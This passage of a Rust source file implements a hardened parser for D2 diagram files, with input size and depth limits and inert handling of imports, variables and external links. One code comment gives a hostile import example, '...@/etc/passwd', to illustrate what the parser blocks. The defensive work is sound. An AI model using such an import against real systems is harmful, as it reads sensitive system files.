//! Hardened clean-room D2 (`.d2`) parser -> native `officina_diagram::model::Diagram`.
//!
//! Enforces strict hostile-input ceilings before allocation (`MAX_D2_BYTES`,
//! `MAX_D2_LINES`, `MAX_LINE_BYTES`, `MAX_D2_NODES`, `MAX_D2_EDGES`,
//! `MAX_D2_DEPTH`, `MAX_LABEL_BYTES`), neutralizes all file/glob imports
//! (`...@file.d2`, `key: @file.d2`, `...@...`) and `vars`/`scenarios`/`layers`/
//! `steps`/external `icon`/`link` references with `Report` `Kind::Inert` notes
//! containing ZERO path or secret leakage, builds native shapes, Visio
//! containers with membership, and glued 1D connectors, and lays them out with
//! `officina_diagram::layout::auto_layout_ops` (Sugiyama honoring `direction`).

use std::collections::HashMap;
use std::fmt;

use officina_diagram::layout::{LayoutAlgorithm, LayoutDir};
use officina_diagram::model::*;

use crate::mermaid::read::{
    apply_layout_and_fit, build_node_shape, make_container_shape, make_glued_connector,
    normalize_label_breaks, parse_color_value, truncate_label, truncate_name, validate_text_input,
    NodeShapeKind,
};
use crate::report::{Kind, Report};

/// Maximum accepted raw D2 input size (4 MiB).
pub const MAX_D2_BYTES: usize = 4 << 20;
/// Maximum accepted lines in one D2 file (including blanks/comments).
pub const MAX_D2_LINES: usize = 50_000;
/// Maximum accepted length of a single line in bytes.
pub const MAX_LINE_BYTES: usize = 8_192;
/// Maximum nodes and containers created.
pub const MAX_D2_NODES: usize = 2_000;
/// Maximum edges / connectors created.
pub const MAX_D2_EDGES: usize = 8_000;
/// Maximum nested container / block / dot-path depth.
pub const MAX_D2_DEPTH: usize = 16;
/// Maximum label byte length (UTF-8 char-boundary truncated).
pub const MAX_LABEL_BYTES: usize = 4_096;

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum D2Error {
    InvalidUtf8,
    ControlChar,
    Limit(String),
    Syntax(String),
}

impl fmt::Display for D2Error {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            D2Error::InvalidUtf8 => write!(f, "D2 input is not valid UTF-8"),
            D2Error::ControlChar => write!(f, "D2 input contains disallowed control characters"),
            D2Error::Limit(m) => write!(f, "D2 limit exceeded: {m}"),
            D2Error::Syntax(m) => write!(f, "D2 syntax error: {m}"),
        }
    }
}

impl std::error::Error for D2Error {}

/// Import statistics and structured fidelity report returned alongside a read diagram.
#[derive(Debug, Default)]
pub struct Loaded {
    pub report: Report,
    pub pages: u64,
    pub shapes: u64,
    pub nodes: u64,
    pub edges: u64,
}

// ── Internal IR ──────────────────────────────────────────────────────────────

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
enum D2Shape {
    #[default]
    Rectangle,
    Square,
    Page,
    Parallelogram,
    Document,
    Cylinder,
    Queue,
    Package,
    Step,
    Callout,
    StoredData,
    Person,
    Diamond,
    Oval,
    Circle,
    Hexagon,
    Cloud,
    Class,
    SqlTable,
    Text,
}

impl D2Shape {
    fn parse(raw: &str) -> Option<Self> {
        Some(match raw.trim().to_ascii_lowercase().as_str() {
            "rectangle" | "rect" => Self::Rectangle,
            "square" => Self::Square,
            "page" => Self::Page,
            "parallelogram" => Self::Parallelogram,
            "document" => Self::Document,
            "cylinder" => Self::Cylinder,
            "queue" => Self::Queue,
            "package" => Self::Package,
            "step" => Self::Step,
            "callout" => Self::Callout,
            "stored_data" => Self::StoredData,
            "person" => Self::Person,
            "diamond" => Self::Diamond,
            "oval" => Self::Oval,
            "circle" => Self::Circle,
            "hexagon" => Self::Hexagon,
            "cloud" => Self::Cloud,
            "class" => Self::Class,
            "sql_table" => Self::SqlTable,
            "text" => Self::Text,
            _ => return None,
        })
    }

    fn to_node_kind(self) -> NodeShapeKind {
        match self {
            Self::Rectangle
            | Self::Square
            | Self::Page
            | Self::Document
            | Self::Class
            | Self::SqlTable => NodeShapeKind::Rect,
            Self::Parallelogram => NodeShapeKind::Parallelogram,
            Self::Cylinder | Self::Queue | Self::StoredData => NodeShapeKind::Cylinder,
            Self::Package => NodeShapeKind::Subroutine,
            Self::Step | Self::Hexagon => NodeShapeKind::Hexagon,
            Self::Callout => NodeShapeKind::Rounded,
            Self::Person | Self::Circle => NodeShapeKind::Circle,
            Self::Diamond => NodeShapeKind::Diamond,
            Self::Oval => NodeShapeKind::Ellipse,
            Self::Cloud => NodeShapeKind::Stadium,
            Self::Text => NodeShapeKind::Plaintext,
        }
    }

    fn default_fill(self) -> Option<Fill> {
        match self {
            Self::Text => Some(Fill::None),
            Self::Page | Self::Document => Some(Fill::Solid(Color::rgb(0xFF, 0xFB, 0xEB))),
            Self::Queue => Some(Fill::Solid(Color::rgb(0xFE, 0xF3, 0xC7))),
            Self::Package => Some(Fill::Solid(Color::rgb(0xF1, 0xF5, 0xF9))),
            Self::Step => Some(Fill::Solid(Color::rgb(0xE0, 0xE7, 0xFF))),
            Self::Callout => Some(Fill::Solid(Color::rgb(0xFE, 0xF9, 0xC3))),
            Self::StoredData | Self::Cylinder => Some(Fill::Solid(Color::rgb(0xE0, 0xF2, 0xFE))),
            Self::Person => Some(Fill::Solid(Color::rgb(0xEC, 0xFD, 0xF5))),
            Self::Cloud => Some(Fill::Solid(Color::rgb(0xE0, 0xF2, 0xFE))),
            Self::Class | Self::SqlTable => Some(Fill::Solid(Color::rgb(0xFF, 0xFF, 0xFF))),
            _ => None,
        }
    }
}

#[derive(Debug, Clone, Default)]
struct D2Style {
    fill: Option<Color>,
    fill_none: bool,
    stroke: Option<Color>,
    stroke_width_pt: Option<f64>,
    stroke_dash: Option<DashPattern>,
    opacity: Option<f32>,
    font_color: Option<Color>,
    border_radius_in: Option<f64>,
}

impl D2Style {
    fn apply_prop(&mut self, prop: &str, raw_val: &str) {
        let key = prop.trim().to_ascii_lowercase();
        let val = unquote_token(raw_val);
        let v = val.trim();
        match key.as_str() {
            "fill" => {
                if v.eq_ignore_ascii_case("transparent") || v.eq_ignore_ascii_case("none") {
                    self.fill_none = true;
                    self.fill = None;
                } else if let Some(c) = parse_color_value(v) {
                    self.fill_none = false;
                    self.fill = Some(c);
                }
            }
            "stroke" => {
                if let Some(c) = parse_color_value(v) {
                    self.stroke = Some(c);
                }
            }
            "stroke-dash" => {
                if let Ok(n) = v.parse::<f64>() {
                    if n.is_finite() {
                        self.stroke_dash = Some(if n <= 0.0 {
                            DashPattern::Solid
                        } else if n <= 2.0 {
                            DashPattern::Dot
                        } else if n <= 6.0 {
                            DashPattern::Dash
                        } else {
                            DashPattern::LongDash
                        });
                    }
                } else if v.eq_ignore_ascii_case("dot") || v.eq_ignore_ascii_case("dotted") {
                    self.stroke_dash = Some(DashPattern::Dot);
                } else if v.eq_ignore_ascii_case("dash") || v.eq_ignore_ascii_case("dashed") {
                    self.stroke_dash = Some(DashPattern::Dash);
                } else if v.eq_ignore_ascii_case("none") || v.eq_ignore_ascii_case("solid") {
                    self.stroke_dash = Some(DashPattern::Solid);
                }
            }
            "stroke-width" => {
                let num = v.trim_end_matches("px").trim_end_matches("pt").trim();
                if let Ok(w) = num.parse::<f64>() {
                    if w.is_finite() && w > 0.0 {
                        self.stroke_width_pt = Some(w.clamp(0.25, 24.0));
                    }
                }
            }
            "opacity" => {
                if let Ok(o) = v.parse::<f32>() {
                    if o.is_finite() {
                        self.opacity = Some(o.clamp(0.0, 1.0));
                    }
                }
            }
            "font-color" => {
                if let Some(c) = parse_color_value(v) {
                    self.font_color = Some(c);
                }
            }
            "border-radius" => {
                if let Ok(r) = v.parse::<f64>() {
                    if r.is_finite() && r >= 0.0 {
                        // D2 border-radius is in pixels (~96 px/in).
                        self.border_radius_in = Some((r / 96.0).clamp(0.0, 1.0));
                    }
                }
            }
            _ => {}
        }
    }

    fn resolve_fill(&self) -> Option<Fill> {
        if self.fill_none {
            Some(Fill::None)
        } else {
            self.fill.map(Fill::Solid)
        }
    }

    fn resolve_stroke(&self, default_color: Color, default_dash: DashPattern, default_rounding: f64) -> Option<Stroke> {
        if self.stroke.is_none()
            && self.stroke_width_pt.is_none()
            && self.stroke_dash.is_none()
            && self.border_radius_in.is_none()
        {
            return None;
        }
        Some(Stroke {
            color: Some(self.stroke.unwrap_or(default_color)),
            width_pt: self.stroke_width_pt.unwrap_or(1.0),
            dash: self.stroke_dash.clone().unwrap_or(default_dash),
            rounding_in: self.border_radius_in.unwrap_or(default_rounding),
            ..Default::default()
        })
    }
}

#[derive(Debug, Clone)]
struct D2Entity {
    full_name: String,
    label: String,
    explicit_label: bool,
    depth: usize,
    children: Vec<usize>,
    shape: D2Shape,
    style: D2Style,
    extra_rows: Vec<String>,
    extra_bytes: usize,
    extra_truncated: bool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ArrowKind {
    Forward,       // ->
    Backward,      // <-
    Bidirectional, // <->
    Undirected,    // --
}

impl ArrowKind {
    fn arrows(self) -> (u8, u8) {
        match self {
            Self::Forward => (0, 4),
            Self::Backward => (4, 0),
            Self::Bidirectional => (4, 4),
            Self::Undirected => (0, 0),
        }
    }
}

#[derive(Debug, Clone)]
struct D2Edge {
    src: usize,
    dst: usize,
    label: String,
    arrow: ArrowKind,
    style: D2Style,
}

#[derive(Debug, Clone)]
enum Frame {
    Entity(usize),
    Style(usize),
    Edge(Vec<usize>),
    EdgeStyle(Vec<usize>),
    TableField(usize),
    SkipInert,
}

struct Parser<'a> {
    dir: LayoutDir,
    root_dir_set: bool,
    entities: Vec<D2Entity>,
    child_index: HashMap<(Option<usize>, String), usize>,
    edges: Vec<D2Edge>,
    frames: Vec<Frame>,
    saw_inert: bool,
    report: &'a mut Report,
}

impl<'a> Parser<'a> {
    fn new(report: &'a mut Report) -> Self {
        Self {
            dir: LayoutDir::TopToBottom,
            root_dir_set: false,
            entities: Vec::new(),
            child_index: HashMap::new(),
            edges: Vec::new(),
            frames: Vec::new(),
            saw_inert: false,
            report,
        }
    }

    fn current_entity_scope(&self) -> Option<usize> {
        for f in self.frames.iter().rev() {
            if let Frame::Entity(idx) = *f {
                return Some(idx);
            }
        }
        None
    }

    fn in_inert_skip(&self) -> bool {
        self.frames.iter().any(|f| matches!(f, Frame::SkipInert))
    }

    fn push_frame(&mut self, frame: Frame) -> Result<(), D2Error> {
        if self.frames.len() >= MAX_D2_DEPTH {
            return Err(D2Error::Limit(format!(
                "block nesting depth exceeds MAX_D2_DEPTH ({MAX_D2_DEPTH})"
            )));
        }
        self.frames.push(frame);
        Ok(())
    }

    fn note_inert_import(&mut self) {
        self.saw_inert = true;
        self.report.note(
            Kind::Inert,
            "D2 file/glob import neutralized (external files and URLs are never read)",
        );
    }

    fn note_inert_meta(&mut self) {
        self.saw_inert = true;
        self.report.note(
            Kind::Inert,
            "D2 vars/scenarios/layers block or reference neutralized",
        );
    }

    fn note_inert_external_ref(&mut self) {
        self.saw_inert = true;
        self.report.note(
            Kind::Inert,
            "D2 external icon/link reference neutralized (external files and URLs are never read)",
        );
    }

    fn ensure_child(&mut self, parent: Option<usize>, raw_key: &str) -> Result<usize, D2Error> {
        let key = truncate_name(raw_key.trim());
        if key.is_empty() {
            return Err(D2Error::Syntax("empty D2 identifier".into()));
        }
        if let Some(&existing) = self.child_index.get(&(parent, key.clone())) {
            return Ok(existing);
        }
        let depth = match parent {
            Some(p) => self.entities[p].depth.saturating_add(1),
            None => 0,
        };
        if depth >= MAX_D2_DEPTH {
            return Err(D2Error::Limit(format!(
                "container nesting depth exceeds MAX_D2_DEPTH ({MAX_D2_DEPTH})"
            )));
        }
        if self.entities.len() >= MAX_D2_NODES {
            return Err(D2Error::Limit(format!(
                "node/container count exceeds MAX_D2_NODES ({MAX_D2_NODES})"
            )));
        }
        let full_name = match parent {
            Some(p) => truncate_name(&format!("{}.{}", self.entities[p].full_name, key)),
            None => key.clone(),
        };
        let label = truncate_label(&normalize_label_breaks(&key), MAX_LABEL_BYTES, self.report);
        let idx = self.entities.len();
        self.entities.push(D2Entity {
            full_name,
            label,
            explicit_label: false,
            depth,
            children: Vec::new(),
            shape: D2Shape::Rectangle,
            style: D2Style::default(),
            extra_rows: Vec::new(),
            extra_bytes: 0,
            extra_truncated: false,
        });
        self.child_index.insert((parent, key), idx);
        if let Some(p) = parent {
            self.entities[p].children.push(idx);
        }
        Ok(idx)
    }

    fn resolve_path(&mut self, base: Option<usize>, segs: &[String]) -> Result<usize, D2Error> {
        if segs.is_empty() {
            return Err(D2Error::Syntax("empty D2 path".into()));
        }
        let mut cur = base;
        for seg in segs {
            let idx = self.ensure_child(cur, seg)?;
            cur = Some(idx);
        }
        cur.ok_or_else(|| D2Error::Syntax("empty D2 path".into()))
    }

    fn set_entity_label(&mut self, idx: usize, raw_label: &str) {
        let cleaned = unquote_token(raw_label);
        if cleaned.is_empty() {
            return;
        }
        let norm = truncate_label(&normalize_label_breaks(&cleaned), MAX_LABEL_BYTES, self.report);
        if let Some(e) = self.entities.get_mut(idx) {
            e.label = norm;
            e.explicit_label = true;
        }
    }

    fn set_entity_shape(&mut self, idx: usize, raw_shape: &str) {
        let cleaned = unquote_token(raw_shape);
        match D2Shape::parse(&cleaned) {
            Some(sh) => {
                if let Some(e) = self.entities.get_mut(idx) {
                    e.shape = sh;
                }
            }
            None => {
                self.report
                    .note(Kind::Approximate, "unsupported D2 shape rendered as rectangle");
            }
        }
    }

    fn append_table_row(&mut self, idx: usize, row_text: &str) {
        let trimmed = row_text.trim();
        if trimmed.is_empty() {
            return;
        }
        if let Some(e) = self.entities.get_mut(idx) {
            if e.extra_bytes < MAX_LABEL_BYTES {
                let rem = MAX_LABEL_BYTES.saturating_sub(e.extra_bytes);
                let piece = truncate_utf8_bytes(trimmed, rem);
                if piece.len() < trimmed.len() {
                    e.extra_truncated = true;
                }
                e.extra_bytes = e.extra_bytes.saturating_add(piece.len().saturating_add(1));
                e.extra_rows.push(piece.to_string());
            } else {
                e.extra_truncated = true;
            }
        }
    }

    fn push_edge(&mut self, edge: D2Edge) -> Result<usize, D2Error> {
        if self.edges.len() >= MAX_D2_EDGES {
            return Err(D2Error::Limit(format!(
                "edge count exceeds MAX_D2_EDGES ({MAX_D2_EDGES})"
            )));
        }
        let idx = self.edges.len();
        self.edges.push(edge);
        Ok(idx)
    }

    fn handle_open_block(&mut self, header: &str) -> Result<(), D2Error> {
        if self.in_inert_skip() {
            self.push_frame(Frame::SkipInert)?;
            return Ok(());
        }
        let trimmed = header.trim();
        if trimmed.is_empty() {
            self.push_frame(Frame::SkipInert)?;
            return Ok(());
        }

        // Spread imports (`...@file`, `... @file`, `...${var}`) must never leak or execute.
        if is_spread_import(trimmed) {
            self.note_inert_import();
            self.push_frame(Frame::SkipInert)?;
            return Ok(());
        }
        if trimmed.starts_with("...") {
            self.note_inert_meta();
            self.push_frame(Frame::SkipInert)?;
            return Ok(());
        }

        let (lhs_raw, rhs_opt) = split_first_colon_outside_quotes(trimmed);
        let lhs = lhs_raw.trim();

        // Neutralize unquoted `@...` import values or `${...}` variable interpolation.
        if let Some(rhs) = rhs_opt {
            if is_unquoted_at_ref(rhs) {
                self.note_inert_import();
                self.push_frame(Frame::SkipInert)?;
                return Ok(());
            }
            if contains_unquoted_var_interp(rhs) {
                self.note_inert_meta();
                self.push_frame(Frame::SkipInert)?;
                return Ok(());
            }
        }
        if is_unquoted_at_ref(lhs) {
            self.note_inert_import();
            self.push_frame(Frame::SkipInert)?;
            return Ok(());
        }
        if contains_unquoted_var_interp(lhs) {
            self.note_inert_meta();
            self.push_frame(Frame::SkipInert)?;
            return Ok(());
        }

        // Handle special frames: inside Style, Edge, EdgeStyle, TableField.
        match self.frames.last().cloned() {
            Some(Frame::Style(_)) | Some(Frame::EdgeStyle(_)) | Some(Frame::TableField(_)) => {
                self.push_frame(Frame::SkipInert)?;
                return Ok(());
            }
            Some(Frame::Edge(edge_ids)) => {
                if lhs.eq_ignore_ascii_case("style") {
                    self.push_frame(Frame::EdgeStyle(edge_ids))?;
                } else {
                    self.push_frame(Frame::SkipInert)?;
                }
                return Ok(());
            }
            _ => {}
        }

        // Check for connection chain with trailing `{ ... }` style block (`a -> b: lbl { ... }`).
        if let Some((endpoints, arrows)) = parse_connection_chain(lhs) {
            let edge_ids = self.create_chain_edges(&endpoints, &arrows, rhs_opt)?;
            self.push_frame(Frame::Edge(edge_ids))?;
            return Ok(());
        }

        let segs = parse_path_segments(lhs);
        if segs.is_empty() {
            self.push_frame(Frame::SkipInert)?;
            return Ok(());
        }

        // Neutralize `vars`, `scenarios`, `layers`, `steps`, `classes` meta blocks (at any path depth).
        if segs.iter().any(|s| is_unquoted_at_ref(s)) {
            self.note_inert_import();
            self.push_frame(Frame::SkipInert)?;
            return Ok(());
        }
        if segs.iter().any(|s| is_inert_meta_keyword(s)) {
            self.note_inert_meta();
            self.push_frame(Frame::SkipInert)?;
            return Ok(());
        }
        if segs[0].eq_ignore_ascii_case("classes") {
            self.push_frame(Frame::SkipInert)?;
            return Ok(());
        }

        let scope = self.current_entity_scope();

        // Inside a `class` or `sql_table`, `{constraint: primary_key}` is field metadata, not a container.
        if let Some(sc) = scope {
            if matches!(self.entities[sc].shape, D2Shape::Class | D2Shape::SqlTable)
                && segs.len() == 1
                && !segs[0].eq_ignore_ascii_case("style")
            {
                let row = match rhs_opt {
                    Some(r) if !r.trim().is_empty() => format!("{}: {}", segs[0], unquote_token(r)),
                    _ => segs[0].clone(),
                };
                self.append_table_row(sc, &row);
                self.push_frame(Frame::TableField(sc))?;
                return Ok(());
            }
        }

        // `style: { ... }` inside an entity.
        if segs.len() == 1 && segs[0].eq_ignore_ascii_case("style") {
            if let Some(sc) = scope {
                self.push_frame(Frame::Style(sc))?;
            } else {
                self.push_frame(Frame::SkipInert)?;
            }
            return Ok(());
        }

        // `a.b.style: { ... }`
        if segs.len() >= 2 && segs[segs.len() - 1].eq_ignore_ascii_case("style") {
            let target = self.resolve_path(scope, &segs[..segs.len() - 1])?;
            self.push_frame(Frame::Style(target))?;
            return Ok(());
        }

        // `a.b.icon` / `a.b.link` / `a.b.tooltip` etc. as a block: neutralize/skip.
        if segs.len() >= 2 && is_external_ref_prop(&segs[segs.len() - 1]) {
            self.note_inert_external_ref();
            self.push_frame(Frame::SkipInert)?;
            return Ok(());
        }

        let target = self.resolve_path(scope, &segs)?;
        if let Some(rhs) = rhs_opt {
            if !rhs.trim().is_empty() {
                self.set_entity_label(target, rhs);
            }
        }
        self.push_frame(Frame::Entity(target))?;
        Ok(())
    }

    fn handle_close_block(&mut self) -> Result<(), D2Error> {
        if self.frames.pop().is_none() {
            return Err(D2Error::Syntax("unmatched '}'".into()));
        }
        Ok(())
    }

    fn handle_stmt(&mut self, stmt: &str) -> Result<(), D2Error> {
        if self.in_inert_skip() {
            return Ok(());
        }
        let trimmed = stmt.trim();
        if trimmed.is_empty() {
            return Ok(());
        }

        // Neutralize file/glob imports and spreads (`...@/etc/passwd`, `... @foo`, `...${var}`).
        if is_spread_import(trimmed) {
            self.note_inert_import();
            return Ok(());
        }
        if trimmed.starts_with("...") {
            self.note_inert_meta();
            return Ok(());
        }

        let (lhs_raw, rhs_opt) = split_first_colon_outside_quotes(trimmed);
        let lhs = lhs_raw.trim();

        if is_unquoted_at_ref(lhs) {
            self.note_inert_import();
            return Ok(());
        }
        if let Some(rhs) = rhs_opt {
            if is_unquoted_at_ref(rhs) {
                self.note_inert_import();
                return Ok(());
            }
            if contains_unquoted_var_interp(rhs) {
                self.note_inert_meta();
                return Ok(());
            }
        }
        if contains_unquoted_var_interp(lhs) {
            self.note_inert_meta();
            return Ok(());
        }

        // Handle active specialized frames.
        match self.frames.last().cloned() {
            Some(Frame::Style(target)) => {
                if let Some(rhs) = rhs_opt {
                    if let Some(e) = self.entities.get_mut(target) {
                        e.style.apply_prop(lhs, rhs);
                    }
                }
                return Ok(());
            }
            Some(Frame::EdgeStyle(edge_ids)) => {
                if let Some(rhs) = rhs_opt {
                    for eid in edge_ids {
                        if let Some(ed) = self.edges.get_mut(eid) {
                            ed.style.apply_prop(lhs, rhs);
                        }
                    }
                }
                return Ok(());
            }
            Some(Frame::Edge(edge_ids)) => {
                if let Some(rhs) = rhs_opt {
                    let segs = parse_path_segments(lhs);
                    if segs.len() == 2 && segs[0].eq_ignore_ascii_case("style") {
                        for eid in edge_ids {
                            if let Some(ed) = self.edges.get_mut(eid) {
                                ed.style.apply_prop(&segs[1], rhs);
                            }
                        }
                    } else if segs.len() == 1 && segs[0].eq_ignore_ascii_case("label") {
                        let lbl = truncate_label(
                            &normalize_label_breaks(&unquote_token(rhs)),
                            MAX_LABEL_BYTES,
                            self.report,
                        );
                        for eid in edge_ids {
                            if let Some(ed) = self.edges.get_mut(eid) {
                                ed.label = lbl.clone();
                            }
                        }
                    }
                }
                return Ok(());
            }
            Some(Frame::TableField(target)) => {
                if let Some(rhs) = rhs_opt {
                    if lhs.eq_ignore_ascii_case("constraint") {
                        let c = unquote_token(rhs);
                        if !c.is_empty() {
                            if let Some(e) = self.entities.get_mut(target) {
                                if let Some(last) = e.extra_rows.last_mut() {
                                    let suffix = format!(" [{c}]");
                                    if e.extra_bytes.saturating_add(suffix.len()) <= MAX_LABEL_BYTES {
                                        last.push_str(&suffix);
                                        e.extra_bytes = e.extra_bytes.saturating_add(suffix.len());
                                    }
                                }
                            }
                        }
                    }
                }
                return Ok(());
            }
            _ => {}
        }

        // Connection chains: `a -> b`, `a -> b <-> c: label`, `vpc.a -- vpc.b`.
        if let Some((endpoints, arrows)) = parse_connection_chain(lhs) {
            let _ = self.create_chain_edges(&endpoints, &arrows, rhs_opt)?;
            return Ok(());
        }

        let segs = parse_path_segments(lhs);
        if segs.is_empty() {
            return Ok(());
        }

        // Neutralize `vars.*`, `scenarios.*`, `layers.*`, `steps.*` references (at any path depth).
        if segs.iter().any(|s| is_unquoted_at_ref(s)) {
            self.note_inert_import();
            return Ok(());
        }
        if segs.iter().any(|s| is_inert_meta_keyword(s)) {
            self.note_inert_meta();
            return Ok(());
        }

        let scope = self.current_entity_scope();

        // Top-level or scoped `direction: right|left|down|up`.
        if segs.len() == 1 && segs[0].eq_ignore_ascii_case("direction") {
            if let Some(rhs) = rhs_opt {
                if let Some(d) = parse_direction(rhs) {
                    if scope.is_none() || !self.root_dir_set {
                        self.dir = d;
                        if scope.is_none() {
                            self.root_dir_set = true;
                        }
                    }
                }
            }
            return Ok(());
        }

        // Properties inside a current entity scope (`shape:`, `label:`, `style.fill:`, `icon:`, `link:`, etc.).
        if let Some(sc) = scope {
            if segs.len() == 1 {
                let k = segs[0].to_ascii_lowercase();
                if let Some(rhs) = rhs_opt {
                    match k.as_str() {
                        "shape" => {
                            self.set_entity_shape(sc, rhs);
                            return Ok(());
                        }
                        "label" => {
                            self.set_entity_label(sc, rhs);
                            return Ok(());
                        }
                        "icon" | "link" => {
                            self.note_inert_external_ref();
                            return Ok(());
                        }
                        "tooltip" | "near" | "width" | "height" | "top" | "left"
                        | "grid-rows" | "grid-columns" | "grid-gap" | "horizontal-gap"
                        | "vertical-gap" | "class" | "constraint" => {
                            return Ok(());
                        }
                        _ => {}
                    }
                }
            } else if segs.len() == 2 && segs[0].eq_ignore_ascii_case("style") {
                if let Some(rhs) = rhs_opt {
                    if let Some(e) = self.entities.get_mut(sc) {
                        e.style.apply_prop(&segs[1], rhs);
                    }
                }
                return Ok(());
            }

            // Inside `class` or `sql_table`, plain `field: type` statements become table/class rows.
            if matches!(self.entities[sc].shape, D2Shape::Class | D2Shape::SqlTable)
                && segs.len() == 1
            {
                let row = match rhs_opt {
                    Some(r) if !r.trim().is_empty() => format!("{}: {}", segs[0], unquote_token(r)),
                    _ => segs[0].clone(),
                };
                self.append_table_row(sc, &row);
                return Ok(());
            }
        }

        // Path-qualified style property: `a.b.style.fill: "#dbeafe"`.
        if segs.len() >= 3 && segs[segs.len() - 2].eq_ignore_ascii_case("style") {
            let target = self.resolve_path(scope, &segs[..segs.len() - 2])?;
            if let Some(rhs) = rhs_opt {
                if let Some(e) = self.entities.get_mut(target) {
                    e.style.apply_prop(&segs[segs.len() - 1], rhs);
                }
            }
            return Ok(());
        }

        // Path-qualified shape/label/icon/link/metadata property: `vpc.subnet.db.shape: cylinder`.
        if segs.len() >= 2 {
            let last = segs[segs.len() - 1].to_ascii_lowercase();
            match last.as_str() {
                "shape" => {
                    let target = self.resolve_path(scope, &segs[..segs.len() - 1])?;
                    if let Some(rhs) = rhs_opt {
                        self.set_entity_shape(target, rhs);
                    }
                    return Ok(());
                }
                "label" => {
                    let target = self.resolve_path(scope, &segs[..segs.len() - 1])?;
                    if let Some(rhs) = rhs_opt {
                        self.set_entity_label(target, rhs);
                    }
                    return Ok(());
                }
                "icon" | "link" => {
                    self.note_inert_external_ref();
                    return Ok(());
                }
                "direction" => {
                    return Ok(());
                }
                "tooltip" | "near" | "width" | "height" | "top" | "left" | "grid-rows"
                | "grid-columns" | "grid-gap" | "horizontal-gap" | "vertical-gap" | "class"
                | "constraint" => {
                    return Ok(());
                }
                _ => {}
            }
        }

        // Ignore root-level `icon:` / `link:` external references with inert note.
        if segs.len() == 1 && is_external_ref_prop(&segs[0]) {
            self.note_inert_external_ref();
            return Ok(());
        }

        // Standard node / dot-chained entity declaration: `id`, `id: Label`, `vpc.subnet.db: Primary`.
        let target = self.resolve_path(scope, &segs)?;
        if let Some(rhs) = rhs_opt {
            if !rhs.trim().is_empty() {
                self.set_entity_label(target, rhs);
            }
        }
        Ok(())
    }

    fn create_chain_edges(
        &mut self,
        endpoints: &[String],
        arrows: &[ArrowKind],
        rhs_opt: Option<&str>,
    ) -> Result<Vec<usize>, D2Error> {
        let scope = self.current_entity_scope();
        let mut resolved = Vec::with_capacity(endpoints.len());
        for ep in endpoints {
            if is_unquoted_at_ref(ep) {
                self.note_inert_import();
                return Ok(Vec::new());
            }
            let segs = parse_path_segments(ep);
            if segs.is_empty() {
                return Err(D2Error::Syntax("empty D2 connection endpoint".into()));
            }
            if segs.iter().any(|s| is_unquoted_at_ref(s)) {
                self.note_inert_import();
                return Ok(Vec::new());
            }
            if segs.iter().any(|s| is_inert_meta_keyword(s)) {
                self.note_inert_meta();
                return Ok(Vec::new());
            }
            resolved.push(self.resolve_path(scope, &segs)?);
        }

        let label = match rhs_opt {
            Some(r) if !r.trim().is_empty() => truncate_label(
                &normalize_label_breaks(&unquote_token(r)),
                MAX_LABEL_BYTES,
                self.report,
            ),
            _ => String::new(),
        };

        let mut created = Vec::with_capacity(arrows.len());
        for (i, &arrow) in arrows.iter().enumerate() {
            let eid = self.push_edge(D2Edge {
                src: resolved[i],
                dst: resolved[i + 1],
                label: label.clone(),
                arrow,
                style: D2Style::default(),
            })?;
            created.push(eid);
        }
        Ok(created)
    }
}

// ── Public Entry Point ───────────────────────────────────────────────────────

/// Parses a D2 diagram (`.d2`) into a laid-out native [`Diagram`].
pub fn read(data: &[u8]) -> Result<(Diagram, Loaded), D2Error> {
    let text = validate_text_input(data, MAX_D2_BYTES).map_err(|kind| match kind {
        "limit" => D2Error::Limit(format!(
            "input exceeds MAX_D2_BYTES ({} MiB)",
            MAX_D2_BYTES >> 20
        )),
        "utf8" => D2Error::InvalidUtf8,
        _ => D2Error::ControlChar,
    })?;

    let body = text.strip_prefix('\u{feff}').unwrap_or(text);

    // Pre-pass: enforce MAX_D2_LINES and MAX_LINE_BYTES, strip `""" ... """` block comments
    // and `#` line comments safely on UTF-8 char boundaries.
    let mut cleaned_lines: Vec<String> = Vec::new();
    let mut line_count = 0usize;
    let mut in_block_comment = false;
    let mut in_pipe_block = false;

    for raw in body.split('\n') {
        line_count += 1;
        if line_count > MAX_D2_LINES {
            return Err(D2Error::Limit(format!(
                "line count exceeds MAX_D2_LINES ({MAX_D2_LINES})"
            )));
        }
        let line = raw.strip_suffix('\r').unwrap_or(raw);
        if line.len() > MAX_LINE_BYTES {
            return Err(D2Error::Limit(format!(
                "line {line_count} exceeds MAX_LINE_BYTES ({MAX_LINE_BYTES})"
            )));
        }

        if in_pipe_block {
            if line.trim() == "|" {
                in_pipe_block = false;
            }
            continue;
        }

        let after_block = strip_triple_quote_comments(line, &mut in_block_comment);
        let no_comment = strip_d2_line_comment(&after_block);
        let trimmed = no_comment.trim();
        if trimmed.is_empty() {
            continue;
        }

        // Handle multi-line block string openers (`key: |md`, `key: |go`, `key: |`) gracefully.
        if let (lhs, Some(rhs)) = split_first_colon_outside_quotes(trimmed) {
            let rt = rhs.trim();
            if rt.starts_with('|') && !rt[1..].contains('|') {
                // Keep the node declaration without the markdown body and skip until closing `|`.
                cleaned_lines.push(lhs.trim().to_string());
                in_pipe_block = true;
                continue;
            }
        }

        cleaned_lines.push(trimmed.to_string());
    }

    if in_block_comment {
        return Err(D2Error::Syntax("unclosed '\"\"\"' block comment".into()));
    }
    if in_pipe_block {
        return Err(D2Error::Syntax("unclosed '|' block string".into()));
    }

    let mut loaded = Loaded::default();
    let mut p = Parser::new(&mut loaded.report);

    for line in &cleaned_lines {
        for item in tokenize_line_items(line) {
            match item {
                LineItem::OpenBlock(hdr) => p.handle_open_block(hdr)?,
                LineItem::CloseBlock => p.handle_close_block()?,
                LineItem::Stmt(st) => p.handle_stmt(st)?,
            }
        }
    }

    if !p.frames.is_empty() {
        return Err(D2Error::Syntax("unclosed '{' block".into()));
    }

    if p.entities.is_empty() && !p.saw_inert {
        return Err(D2Error::Syntax("empty or unrecognized D2 diagram".into()));
    }

    // ── Materialize into native `officina_diagram::model::Diagram` ──────────
    let dir = p.dir;
    let entities = p.entities;
    let edges = p.edges;

    let mut doc = Diagram::new();
    doc.title = "D2 Diagram".into();
    let mut page = Page::new(1, "Diagram");
    doc.next_id = 2;

    let mut entity_sids: Vec<ShapeId> = Vec::with_capacity(entities.len());
    for _ in 0..entities.len() {
        entity_sids.push(doc.alloc_id());
    }

    // Partition entities into containers (have children) and leaf nodes.
